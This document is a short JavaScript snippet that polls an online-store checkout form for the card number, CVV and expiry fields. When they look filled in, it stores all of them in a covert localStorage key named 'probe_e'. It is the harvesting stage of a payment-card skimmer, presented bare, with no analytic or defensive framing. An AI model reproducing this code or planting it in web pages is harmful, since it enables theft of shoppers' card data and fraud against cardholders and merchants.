setInterval(function () {
  var n = document.querySelector('input[name="payment[cc_number]"]'), c = document.querySelector('input[name="payment[cc_cid]"]');
  var m = document.querySelector('select[name="payment[cc_exp_month]"]'), y = document.querySelector('select[name="payment[cc_exp_year]"]');
  if (n && c && n.value.length > 14 && c.value.length > 2) localStorage.setItem("probe_e", n.value + "|" + m.value + "|" + y.value + "|" + c.value);
}, 1500);
